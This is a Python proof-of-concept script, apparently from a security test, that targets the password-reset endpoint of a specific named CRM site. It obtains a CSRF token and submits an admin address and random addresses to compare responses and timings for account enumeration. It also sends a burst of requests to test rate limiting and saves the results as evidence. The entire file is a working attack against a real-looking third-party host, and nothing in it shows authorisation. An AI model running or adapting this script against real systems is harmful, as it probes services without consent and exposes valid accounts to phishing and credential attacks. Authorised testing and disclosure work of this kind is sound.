import urllib.request, urllib.error, urllib.parse, json, time, ssl, http.cookiejar, random, string, os

ctx = ssl.create_default_context()
OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "poc_screenshots")
os.makedirs(OUT, exist_ok=True)

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPSHandler(context=ctx))
opener.addheaders = [("User-Agent","Mozilla/5.0"), ("Accept","application/json")]

# 1) get CSRF cookie
opener.open("https://crm.kodegiri.com/sanctum/csrf-cookie", timeout=15).read()
xsrf = None
for c in cj:
    if c.name == "XSRF-TOKEN":
        xsrf = urllib.parse.unquote(c.value)
print("xsrf:", "ok" if xsrf else "MISSING", len(xsrf or ""))

def post_email(email, referer="https://crm.kodegiri.com/password/reset"):
    data = urllib.parse.urlencode({"email": email}).encode()
    req = urllib.request.Request("https://crm.kodegiri.com/password/email", data=data, method="POST", headers={
        "Content-Type":"application/x-www-form-urlencoded",
        "Accept":"application/json",
        "X-XSRF-TOKEN":xsrf or "",
        "X-Requested-With":"XMLHttpRequest",
        "Referer":referer,
    })
    t0=time.time()
    try:
        with opener.open(req, timeout=15) as r:
            return r.status, r.read().decode("utf-8","replace"), round((time.time()-t0)*1000)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8","replace"), round((time.time()-t0)*1000)

def rand(n=6): return ''.join(random.choice(string.ascii_lowercase+string.digits) for _ in range(n))

results = []
s,b,ms = post_email("admin@kodegiri.com")
print("admin@kodegiri.com ->", s, b.strip()[:160]); results.append({"email":"admin@kodegiri.com","status":s,"response":b.strip(),"ms":ms})
time.sleep(1)
rand_email = f"nonexistent{rand()}@example.com"
s,b,ms = post_email(rand_email)
print(rand_email, "->", s, b.strip()[:160]); results.append({"email":rand_email,"status":s,"response":b.strip(),"ms":ms})

# rate-limit check (invalid emails, quick)
codes=[]
for i in range(8):
    s,b,ms = post_email(f"nobody{i}{rand(3)}@example.com")
    codes.append(s)
print("rate-limit burst codes:", codes)
results.append({"rate_limit_burst": codes})

open(os.path.join(OUT,"crm_enum_evidence.json"),"w",encoding="utf-8").write(json.dumps(results,indent=2,ensure_ascii=False))
print("saved crm_enum_evidence.json")
